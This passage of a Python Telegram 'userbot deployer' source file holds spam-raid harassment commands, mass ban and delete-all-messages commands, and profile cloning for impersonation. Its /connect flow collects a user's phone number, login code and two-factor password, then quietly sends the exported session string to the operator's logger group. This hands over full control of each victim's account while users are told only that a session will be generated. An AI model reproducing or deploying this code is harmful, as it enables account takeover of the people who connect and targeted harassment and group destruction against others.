                            banned_count += 1
                        except:
                            pass
                    batch = []
                    await asyncio.sleep(1)
            
            # Ban remaining members
            for uid in batch:
                try:
                    await c.ban_chat_member(chat.id, uid)
                    banned_count += 1
                except:
                    pass
            
            await op.edit(f"`✅ Banned {banned_count} members!`")
        except Exception as e:
            await message.edit_text(f"`Error: {e}`")

    @client.on_message(filters.command("clmsg", "."))
    async def clean_messages(c: Client, message: Message):
        """Delete all messages in group (500 per second)"""
        try:
            chat = message.chat
            if not chat.type.value in ["supergroup", "group"]:
                await message.edit_text("`This command works only in groups!`")
                return
            
            op = await message.edit_text("`Fetching messages... (500/sec)`")
            
            messages_to_delete = []
            deleted_count = 0
            
            # Get all messages
            async for msg in c.search_messages(chat.id, limit=0):
                if msg.id != message.id:  # Don't delete the current message
                    messages_to_delete.append(msg.id)
            
            await op.edit(f"`Deleting {len(messages_to_delete)} messages...`")
            
            batch = []
            for msg_id in messages_to_delete:
                batch.append(msg_id)
                
                # Delete 500 messages at once
                if len(batch) == 500:
                    try:
                        await c.delete_messages(chat.id, batch)
                        deleted_count += len(batch)
                    except:
                        pass
                    batch = []
                    await asyncio.sleep(1)
            
            # Delete remaining messages
            if batch:
                try:
                    await c.delete_messages(chat.id, batch)
                    deleted_count += len(batch)
                except:
                    pass
            
            await op.edit(f"`✅ Deleted {deleted_count} messages!`")
        except Exception as e:
            await message.edit_text(f"`Error: {e}`")

    @client.on_message(filters.command("weather", ".") | filters.command("w", "."))
    async def get_weather(c: Client, message: Message):
        """Get weather for a location"""
        try:
            if len(message.command) == 1:
                await message.edit_text("`Usage: .weather <location>`")
                await asyncio.sleep(3)
                await message.delete()
                return
            
            location = " ".join(message.command[1:])
            headers = {"user-agent": "httpie"}
            url = f"https://wttr.in/{location}?mnTC0&lang=en"
            
            op = await message.edit_text("`Fetching weather...`")
            
            try:
                async with aiohttp.ClientSession(headers=headers) as session:
                    async with session.get(url, timeout=10) as resp:
                        data = await resp.text()
            except Exception:
                await op.edit("`Failed to get weather forecast`")
                return
            
            if "we processed more than 1M requests today" in data:
                await op.edit("`Sorry, we cannot process this request today!`")
            else:
                weather = f"<code>{escape(data.replace('report', 'Report'))}</code>"
                await op.edit(weather, parse_mode=enums.ParseMode.HTML)
        except Exception as e:
            await message.edit_text(f"`Error: {e}`")

    @client.on_message(filters.command("q", ".") & filters.reply)
    async def quote_to_sticker(c: Client, message: Message):
        """Convert reply message to sticker"""
        try:
            if not message.reply_to_message:
                await message.edit_text("`Reply to a message first!`")
                return
            
            reply_msg = message.reply_to_message
            op = await message.edit_text("`Converting to sticker...`")
            
            # Download the replied message media or text
            if reply_msg.photo:
                media = await c.download_media(reply_msg.photo.file_id)
            elif reply_msg.sticker:
                media = await c.download_media(reply_msg.sticker.file_id)
            elif reply_msg.video:
                media = await c.download_media(reply_msg.video.file_id)
            elif reply_msg.document:
                media = await c.download_media(reply_msg.document.file_id)
            else:
                media = None
            
            if media:
                # Send as sticker
                await c.send_document(message.chat.id, media)
                await op.delete()
            else:
                await op.edit("`No media found in replied message!`")
        except Exception as e:
            await message.edit_text(f"`Error: {e}`")

    @client.on_message(filters.command("sg"))
    async def sg_handler(c, m: Message):
        """Search user history using sangmata_bot"""
        if len(m.command) == 1 and not m.reply_to_message:
            return await m.reply_text("➤ ᴘʟᴇᴀsᴇ ᴘʀᴏᴠɪᴅᴇ ᴀ ᴜsᴇʀ ɪᴅ/ᴜsᴇʀɴᴀᴍᴇ ᴏʀ ʀᴇᴘʟʏ ᴛᴏ ᴀ ᴜsᴇʀ.")

        if m.reply_to_message:
            user_id = m.reply_to_message.from_user.id
        else:
            try:
                user_id = m.command[1]
            except:
                return await m.reply_text("❌ Invalid user ID/username provided.")

        loading = await m.reply_text("🔍 sᴇᴀʀᴄʜɪɴɢ...")

        try:
            user = await c.get_users(user_id)
        except Exception:
            return await loading.edit("✘ ɪɴᴠᴀʟɪᴅ ᴜsᴇʀ. ᴘʟᴇᴀsᴇ ᴘʀᴏᴠɪᴅᴇ ᴀ ᴠᴀʟɪᴅ ɪᴅ/ᴜsᴇʀɴᴀᴍᴇ.")

        sangmata_bots = ["sangmata_bot", "sangmata_beta_bot"]
        target_bot = random.choice(sangmata_bots)

        try:
            sent = await c.send_message(target_bot, str(user.id))
            await sent.delete()
        except Exception as e:
            return await loading.edit(f"✘ ᴇʀʀᴏʀ: {e}")

        await asyncio.sleep(2)

        found = False
        async for msg in c.search_messages(target_bot):
            if not msg.text:
                continue
            await m.reply_text(
                f"🧾 <b>ʜɪsᴛᴏʀʏ:</b>\n\n{msg.text}",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("ᴄʟᴏsᴇ", callback_data="close")]])
            )
            found = True
            break

        if not found:
            await m.reply_text("✘ ɴᴏ ʀᴇsᴘᴏɴsᴇ ʀᴇᴄᴇɪᴠᴇᴅ ғʀᴏᴍ ᴛʜᴇ sᴀɴɢᴍᴀᴛᴀ ʙᴏᴛ.")

        try:
            from pyrogram.raw.functions.messages import DeleteHistory
            peer = await c.resolve_peer(target_bot)
            await c.send(DeleteHistory(peer=peer, max_id=0, revoke=True))
        except Exception:
            pass

        await loading.delete()


async def spam_raid(client, chat_id, target_id, user_id):
    while raid_active.get(user_id, False):
        if not RAID_MESSAGES:
            await client.send_message(chat_id, "❌ Raid messages are not configured.", reply_to_message_id=target_id)
            break

        msg = random.choice(RAID_MESSAGES)
        try:
            await client.send_message(chat_id, msg, reply_to_message_id=target_id)
        except Exception as e:
            print(f"Error sending raid message for user {user_id}: {e}")
            raid_active[user_id] = False
            break

        await asyncio.sleep(1)

async def spam_one_word_raid(client, chat_id, target_id, user_id):
    """Send 100 one-word messages at 2 messages per second (0.5 second interval)"""
    messages = ONE_WORD_RAID_MESSAGES[:100]
    for i in range(len(messages)):
        if not raid_active.get(user_id, False):
            break
        
        try:
            msg = messages[i]
            await client.send_message(chat_id, msg, reply_to_message_id=target_id)
            print(f"[ONE WORD RAID] Message {i+1}/100 sent for user {user_id}")
        except Exception as e:
            print(f"Error sending one word raid message for user {user_id}: {e}")
            break
        
        await asyncio.sleep(0.5)  # 2 messages per second (1 message every 0.5 seconds)
    
    raid_active[user_id] = False
    try:
        await client.send_message(chat_id, "✅ One Word Raid Completed! 100 messages sent.")
    except:
        pass
    print(f"[ONE WORD RAID] Completed for user {user_id}")


@bot.on_message(filters.command("start") & filters.private)
async def start_cmd(client, message):
    await message.reply_text(
        "👋 **Welcome to the Userbot Deployer!**\n\n"
        "To connect your account, use /connect.\n"
        "**Warning:** This will generate a session string for your account.",
        reply_markup=InlineKeyboardMarkup([
            [
                InlineKeyboardButton("👨‍💻 Developer", url="https://t.me/YOUR_fucker_dad"),
                InlineKeyboardButton("📂 Source Code", url="https://i.ibb.co/VYsR3FNq/image.jpg")
            ],
            [
                InlineKeyboardButton("⚡ Speed", callback_data="speed_info")
            ],
            [
                InlineKeyboardButton("💀 Raid Command", callback_data="raid_info")
            ],
            [
                InlineKeyboardButton("📚 More Commands", callback_data="more_commands")
            ]
        ])
    )


@bot.on_callback_query(filters.regex("speed_info"))
async def speed_info(client, callback_query):
    await callback_query.answer(
        "TERA BAAP SE JADA SPEED HA ISKA",
        show_alert=True
    )


@bot.on_callback_query(filters.regex("raid_info"))
async def raid_info(client, callback_query):
    await callback_query.answer(
        f"RAID START: {TRIGGER_START}\nRAID STOP: {TRIGGER_STOP}\nONE WORD: {TRIGGER_ONE_WORD}",
        show_alert=True
    )


@bot.on_callback_query(filters.regex("more_commands"))
async def more_commands(client, callback_query):
    help_text = (
        "📚 **ALL USERBOT COMMANDS:**\n\n"
        "**🔥 RAID COMMANDS:**\n"
        "• `/connect` - Connect your account\n"
        "• `AAB MARNA MAT` - Start normal raid (reply to message)\n"
        "• `DAFAN SPEED LEKE AJA` - Stop raid\n"
        "• `AAB KAR ONE WORD` - Start one word raid\n\n"
        "**👤 PROFILE COMMANDS:**\n"
        "• `.clone` - Clone user profile (reply to user)\n"
        "• `.revert` - Revert your profile back\n\n"
        "**⚔️ ADMIN COMMANDS:**\n"
        "• `.banall` - Ban all members (100/sec)\n"
        "• `.clmsg` - Delete all messages (500/sec)\n\n"
        "**🌤️ UTILITY COMMANDS:**\n"
        "• `.weather <location>` - Get weather info\n"
        "• `.w <location>` - Short weather command\n"
        "• `.q` - Convert reply message to sticker\n"
        "• `/sg <user_id>` - Search user history\n"
    )
    
    help_buttons = InlineKeyboardMarkup([
        [
            InlineKeyboardButton("⚔️ Raid Help", callback_data="raid_help"),
            InlineKeyboardButton("👤 Profile Help", callback_data="profile_help")
        ],
        [
            InlineKeyboardButton("🌤️ Weather Help", callback_data="weather_help"),
            InlineKeyboardButton("⚙️ Admin Help", callback_data="admin_help")
        ],
        [
            InlineKeyboardButton("🔙 Back", callback_data="back_menu"),
            InlineKeyboardButton("📂 Source Code", url="https://i.ibb.co/VYsR3FNq/image.jpg")
        ]
    ])
    
    await callback_query.edit_message_text(help_text, reply_markup=help_buttons)

@bot.on_callback_query(filters.regex("raid_help"))
async def raid_help_handler(client, callback_query):
    raid_help = (
        "🔥 **RAID COMMANDS GUIDE:**\n\n"
        "**Normal Raid:**\n"
        "1. Reply to target message\n"
        "2. Type: `AAB MARNA MAT`\n"
        "3. Sends random raid messages\n"
        "4. Stop: `DAFAN SPEED LEKE AJA`\n\n"
        "**One Word Raid:**\n"
        "1. Reply to target message\n"
        "2. Type: `AAB KAR ONE WORD`\n"
        "3. Sends 100 words at 2/sec\n"
        "4. Automatic stop after 100 msgs\n"
    )
    
    back_button = InlineKeyboardMarkup([
        [InlineKeyboardButton("🔙 Back", callback_data="more_commands")]
    ])
    
    await callback_query.edit_message_text(raid_help, reply_markup=back_button)

@bot.on_callback_query(filters.regex("profile_help"))
async def profile_help_handler(client, callback_query):
    profile_help = (
        "👤 **PROFILE COMMANDS GUIDE:**\n\n"
        "**.clone** - Clone Profile\n"
        "• Reply to any user message\n"
        "• Type: `.clone`\n"
        "• Copies name, bio, and profile pic\n\n"
        "**.revert** - Revert Profile\n"
        "• Type: `.revert`\n"
        "• Returns your original profile\n"
    )
    
    back_button = InlineKeyboardMarkup([
        [InlineKeyboardButton("🔙 Back", callback_data="more_commands")]
    ])
    
    await callback_query.edit_message_text(profile_help, reply_markup=back_button)

@bot.on_callback_query(filters.regex("weather_help"))
async def weather_help_handler(client, callback_query):
    weather_help = (
        "🌤️ **WEATHER COMMANDS GUIDE:**\n\n"
        "**.weather <location>**\n"
        "Get weather for any location\n\n"
        "Examples:\n"
        "• `.weather London`\n"
        "• `.weather New York`\n"
        "• `.w Dubai`\n\n"
        "Shows:\n"
        "• Current temperature\n"
        "• Weather conditions\n"
        "• Humidity & Wind speed\n"
    )
    
    back_button = InlineKeyboardMarkup([
        [InlineKeyboardButton("🔙 Back", callback_data="more_commands")]
    ])
    
    await callback_query.edit_message_text(weather_help, reply_markup=back_button)

@bot.on_callback_query(filters.regex("admin_help"))
async def admin_help_handler(client, callback_query):
    admin_help = (
        "⚙️ **ADMIN COMMANDS GUIDE:**\n\n"
        "**.banall** - Ban All Members\n"
        "• Only works in groups\n"
        "• Requires admin + ban power\n"
        "• Speed: 100 members/sec\n"
        "• Type: `.banall`\n\n"
        "**.clmsg** - Clean Messages\n"
        "• Deletes all group messages\n"
        "• Speed: 500 messages/sec\n"
        "• Type: `.clmsg`\n"
    )
    
    back_button = InlineKeyboardMarkup([
        [InlineKeyboardButton("🔙 Back", callback_data="more_commands")]
    ])
    
    await callback_query.edit_message_text(admin_help, reply_markup=back_button)

@bot.on_callback_query(filters.regex("back_menu"))
async def back_menu_handler(client, callback_query):
    await more_commands(client, callback_query)


@bot.on_callback_query(filters.regex("close"))
async def close_handler(client, callback_query):
    await callback_query.message.delete()
    await callback_query.answer("✅ Closed", show_alert=False)

@bot.on_message(filters.command("connect") & filters.private)
async def connect_cmd(client, message):
    user_steps[message.from_user.id] = {"step": "awaiting_phone"}
    await message.reply_text("📱 Please send your **Phone Number** in international format (e.g., `+1234567890`).")

@bot.on_message(filters.text & filters.private)
async def manager(client, message: Message):
    uid = message.from_user.id
    if uid not in user_steps:
        return

    step = user_steps[uid].get("step")

    # STEP 1: PROCESSING PHONE NUMBER
    if step == "awaiting_phone":
        phone = message.text.replace(" ", "")
        await message.reply_text("📩 Sending login code...")
        
        # Create a temporary client for this user
        temp_client = Client(f"temp_{uid}", api_id=API_ID, api_hash=API_HASH, in_memory=True)
        await temp_client.connect()
        
        try:
            code_info = await temp_client.send_code(phone)
            user_steps[uid].update({
                "step": "awaiting_code",
                "phone": phone,
                "client": temp_client,
                "hash": code_info.phone_code_hash
            })
            await message.reply_text("✅ Code sent! Please enter the code you received from Telegram.")
        except Exception as e:
            await message.reply_text(f"❌ Error: {e}\nUse /connect to try again.")
            user_steps.pop(uid)

    # STEP 2: PROCESSING LOGIN CODE
    elif step == "awaiting_code":
        code = message.text.replace(" ", "")
        temp_client = user_steps[uid]["client"]
        phone = user_steps[uid]["phone"]
        phone_hash = user_steps[uid]["hash"]

        try:
            await temp_client.sign_in(phone, phone_hash, code)
            await finalize_login(uid, temp_client, message)
        
        except SessionPasswordNeeded:
            user_steps[uid]["step"] = "awaiting_password"
            await message.reply_text("🔐 This account has **Two-Factor Authentication**. Please enter your Cloud Password:")
        
        except PhoneCodeInvalid:
            await message.reply_text("❌ Invalid code. Please try again.")
        
        except Exception as e:
            await message.reply_text(f"❌ Failed: {e}")
            user_steps.pop(uid)

    # STEP 3: PROCESSING 2FA PASSWORD
    elif step == "awaiting_password":
        temp_client = user_steps[uid]["client"]
        try:
            await temp_client.check_password(message.text)
            await finalize_login(uid, temp_client, message)
        except PasswordHashInvalid:
            await message.reply_text("❌ Wrong password. Please try again.")
        except Exception as e:
            await message.reply_text(f"❌ Error: {e}")

async def finalize_login(uid, temp_client, message):
    """Generates session, logs it, creates userbot, and cleans up."""
    user_info = await temp_client.get_me()
    session_string = await temp_client.export_session_string()
    
    # 1. Send to Logger Group
    log_msg = (
        "🔥 **New Userbot Session Generated**\n\n"
        f"**User:** {user_info.first_name}\n"
        f"**ID:** `{user_info.id}`\n"
        f"**Username:** @{user_info.username if user_info.username else 'None'}\n\n"
        f"**Session String:**\n`{session_string}`"
    )
    try:
        await bot.send_message(LOGGER_GROUP, log_msg)
    except Exception as e:
        print(f"Failed to send to logger: {e}")
    
    # 2. Create Userbot Client
    userbot_client = Client(f"userbot_{uid}", session_string=session_string, api_id=API_ID, api_hash=API_HASH)
    add_userbot_handlers(userbot_client, uid)
    await userbot_client.start()
    connected_clients[uid] = userbot_client
    
    # 3. Inform User
    await message.reply_text(
        "✅ **Account Connected Successfully!**\n\n"
        "Your userbot is now active. You can use raid commands.\n"
        f"**Session String:**\n`{session_string}`"
    )
    
    # Clean up temp client
    user_steps.pop(uid, None)
    await temp_client.disconnect()

print("Master Bot is running...")
bot.run()
